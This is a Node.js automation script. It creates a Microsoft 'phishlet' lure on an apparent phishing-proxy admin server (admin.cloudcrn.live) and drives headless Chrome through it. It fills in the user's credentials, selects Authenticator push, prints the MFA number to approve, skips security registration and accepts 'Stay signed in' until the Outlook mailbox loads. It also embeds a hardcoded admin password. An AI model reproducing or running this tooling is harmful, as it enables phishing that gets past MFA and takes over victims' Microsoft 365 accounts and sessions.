'use strict';
// Full sign-in driver: fills creds, selects the Authenticator method, submits,
// prints the MFA number, waits for approval, handles KMSI. Env: U, P, W, CDP_PORT.
const fs = require('fs'); const os = require('os'); const path = require('path'); const { spawn } = require('child_process');
const BASIC = 'Basic ' + Buffer.from('admin:Mathebulalungile!1').toString('base64');
const CHROME = process.env.CHROME_PATH || 'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe';
const CDP = Number(process.env.CDP_PORT || 9260); const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const U = process.env.U, P = process.env.P; const WATCH = Number(process.env.W || 600);
(async () => {
  const lure = (await (await fetch('https://admin.cloudcrn.live/api/lure/new', { method: 'POST', headers: { authorization: BASIC, 'content-type': 'application/json' }, body: JSON.stringify({ phishlet: 'microsoft', label: 'signin3' }) })).json()).url;
  console.log('lure:', lure);
  const profile = path.join(os.tmpdir(), 'sable-si3-' + Math.random().toString(36).slice(2, 7));
  const chrome = spawn(CHROME, ['--headless=new', '--disable-gpu', '--no-first-run', `--user-data-dir=${profile}`, `--remote-debugging-port=${CDP}`, 'about:blank'], { stdio: 'ignore' });
  const cleanup = () => { try { chrome.kill(); } catch (e) {} try { fs.rmSync(profile, { recursive: true, force: true }); } catch (e) {} };
  let t = null; for (let i = 0; i < 80 && !t; i++) { await sleep(250); try { const l = await (await fetch(`http://127.0.0.1:${CDP}/json/list`)).json(); t = l.find((x) => x.type === 'page'); } catch (e) {} }
  const ws = new WebSocket(t.webSocketDebuggerUrl); let id = 0;
  await new Promise((r) => { ws.onopen = r; });
  const cmd = (m, p) => new Promise((r) => { const my = ++id; const h = (e) => { const x = JSON.parse(e.data); if (x.id === my) { ws.removeEventListener('message', h); r(x.result); } }; ws.addEventListener('message', h); ws.send(JSON.stringify({ id: my, method: m, params: p || {} })); });
  const ev = async (x) => { const rr = await cmd('Runtime.evaluate', { expression: x, returnByValue: true, awaitPromise: true }); return rr && rr.result ? rr.result.value : undefined; };
  await cmd('Runtime.enable'); await cmd('Page.enable');
  await cmd('Page.navigate', { url: lure });
  const fill = `(function(){function vis(e){if(!e)return false;var r=e.getBoundingClientRect();var s=getComputedStyle(e);return r.width>0&&r.height>0;}function setv(e,v){var d=Object.getOwnPropertyDescriptor(HTMLInputElement.prototype,'value').set;d.call(e,v);e.dispatchEvent(new Event('input',{bubbles:true}));e.dispatchEvent(new Event('change',{bubbles:true}));}var u=document.querySelector('input[name=loginfmt],input#i0116,input[type=email]');var p=document.querySelector('input[name=passwd],input#i0118,input[type=password]');if(u&&vis(u)&&!u.value){setv(u,${JSON.stringify(U)});return 'user';}if(p&&vis(p)&&!p.value){setv(p,${JSON.stringify(P)});return 'pass';}return '';})()`;
  const clickPrimary = `(function(){var b=document.getElementById('idSIButton9')||document.querySelector('#idBtn_Back,button[type=submit],input[type=submit]');if(b){b.click();return true;}return false;})()`;
  let pickerDone = false, kmsiDone = false, notnowDone = false, doneLogged = false, lastTitle = '', lastNum = '';
  for (let i = 0; i < WATCH / 2.5; i++) {
    await sleep(2500);
    const href = String(await ev('location.href'));
    const title = String(await ev('document.title'));
    const body = String(await ev("document.body?document.body.innerText:''")).replace(/\s+/g, ' ');
    const num = String(await ev("(document.getElementById('idRichContext_DisplaySign')||{}).textContent || ''"));
    var lastHop = lastHop || '', lastHref = lastHref || '';
    if (title !== lastHop || href !== lastHref) { console.log('HOP', i, JSON.stringify(String(title).slice(0,50)), '|', String(href).slice(0,100)); }
    lastHop = title; lastHref = href;
    if (num && num !== lastNum) { console.log('MFA NUMBER = ' + num); lastNum = num; }
    if (/Approve sign in request/.test(body)) { if (title !== lastTitle) console.log('#', i, 'WAITING FOR MFA APPROVAL (number ' + lastNum + ')'); lastTitle = title; continue; }
    if (!notnowDone && /Not now/i.test(body) && /keep your account secure|skipmfaregistration|SAS/i.test(href + body)) {
      notnowDone = true;
      await ev("(function(){var q=[...document.querySelectorAll('button,a,div[role=button],span,input')];var e=q.find(function(x){return (x.innerText||x.value||'').trim()==='Not now'&&x.offsetHeight>0;});if(e){e.click();return true;}return false;})()");
      console.log('#', i, 'clicked Not now'); continue;
    }
    if (/Stay signed in/.test(body) || /KMSI/.test(href) || /idDiv_SAOTCS_Proofs/.test(body)) {
      if (!kmsiDone) { kmsiDone = true; await clickPrimary ? 0 : 0; await ev(clickPrimary); console.log('#', i, 'clicked KMSI Yes'); continue; }
    }
    if (/Verify your identity/.test(body) && !pickerDone) {
      pickerDone = true;
      console.log('picker row:', await ev("(function(){var a=[].slice.call(document.querySelectorAll('*')).filter(function(e){return /Approve a request on my Microsoft Authenticator app/.test(e.textContent)&&e.offsetHeight>0;});var el=a[a.length-1];if(el){el.click();return 'clicked';}return 'none';})()"));
      await sleep(1000); await ev(clickPrimary);
      continue;
    }
    const act = await ev(fill);
    if (act) { console.log('#', i, 'fill', act); await sleep(600); await ev(clickPrimary); continue; }
    if (/Mail - |Outlook/i.test(title) && !/Sign in/i.test(title)) { if (!doneLogged) { doneLogged = true; console.log('REACHED APP:', href, '|', JSON.stringify(title)); } }
    if (/Mail - /i.test(title)) { console.log('SETTLED:', href, '|', JSON.stringify(title)); break; }
    if (title !== lastTitle) { console.log('#', i, JSON.stringify(title), '|', href.slice(0, 70)); lastTitle = title; }
  }
  console.log('final:', String(await ev('location.href')).slice(0, 100), '|', JSON.stringify(await ev('document.title')));
  console.log('CURRENT MFA NUMBER:', String(await ev("(document.getElementById('idRichContext_DisplaySign')||{}).textContent||'none'")));
  ws.close(); cleanup(); process.exit(0);
})().catch((e) => { console.error('FATAL', e); process.exit(1); });
